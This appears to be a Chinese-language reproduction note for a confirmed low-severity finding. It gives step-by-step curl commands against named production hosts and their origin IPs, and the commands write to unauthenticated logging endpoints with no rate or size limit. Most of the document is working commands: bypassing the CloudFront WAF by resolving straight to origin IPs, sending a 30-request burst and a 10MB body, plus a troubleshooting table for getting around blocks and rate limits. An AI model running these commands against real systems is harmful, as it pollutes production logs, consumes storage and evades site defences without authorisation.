# truoux/turstatic POST /api/v1/log 与 /profileError 零凭据不限频不限量写入

来源：task#236 / finding_id=3251（confirmed，low；vuln_class=auth-validate control）
实例：https://www.truoux.org 、https://api.turstatic.com（源站 13.228.139.150 / 18.140.18.236）

## 1. 前置条件
- 两个端点都是前端埋点/错误上报，**无 Cookie、无 Token、无签名、无 CSRF**。
- 必须 `curl --noproxy '*'` 直连；WAF 只在 CloudFront 层，`--resolve` 打源站最稳。
- 只发探测标记，不灌垃圾数据（会真实写日志）。

## 2. 主判据（三发）
```bash
H=api.turstatic.com; IP=13.228.139.150
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C=(--noproxy '*' -sk --resolve $H:443:$IP -A "$UA")

# ① 基线：合法 JSON，任意内容
curl "${C[@]}" -X POST "https://$H/api/v1/log" -H 'Content-Type: application/json' \
  -d '{"probe":"baseline'$(date +%s)'"}' -w '\n%{http_code} %{size_download}\n'
# 期望 200 / 13B / {"errcode":0}

# ② 阴性对照：随机路径
curl "${C[@]}" -o /dev/null -w 'rand %{http_code} %{size_download}\n' -X POST "https://$H/api/v1/zz$(date +%s)"
# 期望 404（证明 ① 是真端点，不是兜底 200）

# ③ 非法 JSON
curl "${C[@]}" -X POST "https://$H/api/v1/log" -H 'Content-Type: application/json' -d '{bad' \
  -w '\n%{http_code} %{size_download}\n'
# 期望 400（说明 body 真被解析）
```

## 3. 不限频 / 不限量（关键判据）
```bash
for i in $(seq 1 30); do
  curl "${C[@]}" -o /dev/null -w "$i %{http_code}\n" -X POST "https://$H/api/v1/log" \
    -H 'Content-Type: application/json' -d "{\"probe\":\"rl$i\"}"
done | sort -k2 | uniq -c -f1
# 实测：30 发全部 200，无 429、无 5xx、无连接断开
```
大 body（源站直连）：
```bash
head -c 10485760 /dev/zero | tr '\0' 'A' > big.txt
curl "${C[@]}" -X POST "https://$H/api/v1/log" -H 'Content-Type: application/json' \
  --data-binary "{\"probe\":\"$(cat big.txt)\"}" -w '\n%{http_code} %{size_download}\n'
# 实测：10MB body 仍 200 {"errcode":0}（无 body size 上限）
```

## 4. 第二个端点
```bash
curl "${C[@]}" -X POST "https://$H/profileError" -H 'Content-Type: application/json' \
  -d '{"probe":"marker'$(date +%s)'"}' -w '\n%{http_code} %{size_download}\n'
# 同构：200 受理
```

## 5. 判据汇总（三条）
1. `POST /api/v1/log` 合法 JSON → `200 / {"errcode":0}`；随机路径 → 404；非法 JSON → 400（端点真实且 body 被解析）；
2. 30 连发无 429/5xx；10MB body 仍 200（无频控、无大小限）；
3. 内容不可回读（没有对应的读接口）⇒ 定性是"无界写入/日志投毒面"，不是信息泄露。

## 6. 失败时的常见原因
| 现象 | 原因 / 处理 |
|---|---|
| 403 / CloudFront 拦截页 | 走了 CDN 且触发规则；改 `--resolve` 打源站 |
| 404 | 端点前缀错（不是 /api/log、不是 /v1/log）；实测是 `/api/v1/log` |
| 400 | JSON 不合法；正常，说明解析到了 |
| 429 | 该实例已加频控 → 本条不成立（但可换源站 IP 或试 /profileError） |
| 000 / 空 | 没加 `--noproxy '*'` |

## 7. 影响与边界（如实）
- 成立：未认证匿名者可无限量写入生产日志/错误上报通道（日志投毒、磁盘/配额消耗、污染监控告警、给后续取证埋噪声）。
- **未做**：未尝试日志内容注入下游（如伪造 UA/IP 字段触发别处解析）、未做容量耗尽验证、**未做删除**、不可回读（无读接口）。
- 定级 low：无数据泄露、无权限变更。